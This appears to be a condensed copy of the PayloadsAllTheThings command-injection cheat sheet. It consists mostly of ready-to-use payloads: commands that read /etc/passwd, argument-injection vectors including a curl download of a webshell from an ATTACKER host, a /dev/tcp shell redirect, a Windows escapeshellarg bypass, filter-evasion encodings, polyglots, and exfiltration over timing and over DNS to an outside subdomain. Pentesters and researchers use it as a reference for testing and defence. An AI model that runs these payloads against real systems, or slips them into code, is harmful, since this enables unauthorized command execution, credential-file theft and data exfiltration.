# PayloadsAllTheThings - Command Injection
Source: https://swisskyrepo.github.io/PayloadsAllTheThings/Command%20Injection/
Scraped: 2026-11-29

## Tools
- commixproject/commix - automated OS command injection exploitation.
- projectdiscovery/interactsh - OOB interaction server/client.

## Example sink (PHP)
`system("ping -c 4 " . $_GET['ip'])` -> input `8.8.8.8; cat /etc/passwd` runs both.

## Chaining
`;` sequential, `&&` on success, `||` on failure, `&` background, `|` pipe.

## Argument injection (append args to an existing command)
When you can only ADD arguments to a known binary. Use SonarSource "Argument Injection Vectors" to find the flag. Examples:
- Chrome: `chrome '--gpu-launcher="id>/tmp/foo"'`
- SSH: `ssh '-oProxyCommand="touch /tmp/foo"' foo@foo`
- psql: `psql -o'|id>/tmp/foo'`
- curl (write a webshell when no direct exec): `curl http://ATTACKER/ -o webshell.php` (`-o` writes to file).
- WorstFit (Orange Tsai 2025): on Windows, fullwidth double quotes U+FF02 (`＂`) instead of U+0022 bypass escapeshellarg -> e.g. `＂ --use-askpass=calc ＂` against `wget.exe -q <url>` even through escapeshellarg.

## Inside a command (inline substitution)
`` original `cat /etc/passwd` `` or `original $(cat /etc/passwd)`.

## Filter bypasses
### No space
- `$IFS` / `${IFS}` (Internal Field Separator = whitespace): `cat${IFS}/etc/passwd`, `ls${IFS}-la`.
- Brace expansion: `{cat,/etc/passwd}`.
- Input redirection `<`: `cat</etc/passwd`, `sh</dev/tcp/127.0.0.1/4242`.
- ANSI-C quoting: `X=$'uname\x20-a'&&$X`.
- Tab (hex 09): `;ls%09-al%09/home`.
- Windows env substring: `ping%CommonProgramFiles:~10,-18%127.0.0.1`.
### Line return / backslash-newline
newline runs commands in sequence; `cat /et\<newline>c/pa\<newline>sswd`. URL-enc `%5C%0A`.
### Tilde expansion: `echo ~+`, `echo ~-`.
### Brace expansion variants: `{,ifconfig,eth0}`, `{l,-lh}s`, `{,/?s?/?i?/c?t,/e??/p??s??,}`.
### Char filter (no `/` or backslash):
- `${HOME:0:1}` = `/`: `cat ${HOME:0:1}etc${HOME:0:1}passwd`.
- `tr`: `cat $(echo . | tr '!-0' '"-1')etc...passwd`.
### Hex encoding: `cat \`echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"\``; `xxd -r -p <<< 2f6574632f706173737764`.
### Quotes (break token matching): `w'h'o'am'i`, `wh""oami`, backticks `wh\`\`oami`, backslash `w\ho\am\i`.
### `$@`/`$()`: `who$@ami`, `who$()ami`, `who$(echo am)i`.
### Variable expansion: `/???/??t /???/p??s??`; `cat ${test//hhh\/hm/}`.
### Wildcards (Windows): `powershell C:\*\*2\n??e*d.*?` (notepad), `@^p^o^w^e^r^shell c:\*\*32\c*?c.e?e` (calc).
### Random case (Windows, case-insensitive): `wHoAmi`.

## Data exfiltration
### Time-based char-by-char: `time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi` (5s if correct).
### DNS-based: `for i in $(ls /) ; do host "$i.<subdomain>.d.zhack.ca"; done` (dnsbin/interactsh/Collaborator).

## Polyglot (works across quote contexts)
- `1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}`
- `/*$(sleep 5)\`sleep 5\`\`*/-sleep(5)-'/*$(sleep 5)\`sleep 5\` #*/-sleep(5)||'"||sleep(5)||"/*\`*/`

## Tricks
- Background long commands so a timeout-kill doesn't abort: `nohup sleep 120 > /dev/null &`.
- `--` ends options -> everything after is a filename/arg (removes trailing args / neutralizes injected options).

## Key references it cites
Staaldraad "Argument Injection and getting past Shellwords.escape"; SonarSource Argument Injection Vectors; Leon Juranic "Unix Wildcards Gone Wild"; Kacper Szurek escapeshellarg/escapeshellcmd bypass (GitList); Orange Tsai WorstFit; SecurityCafe time-based exfil.
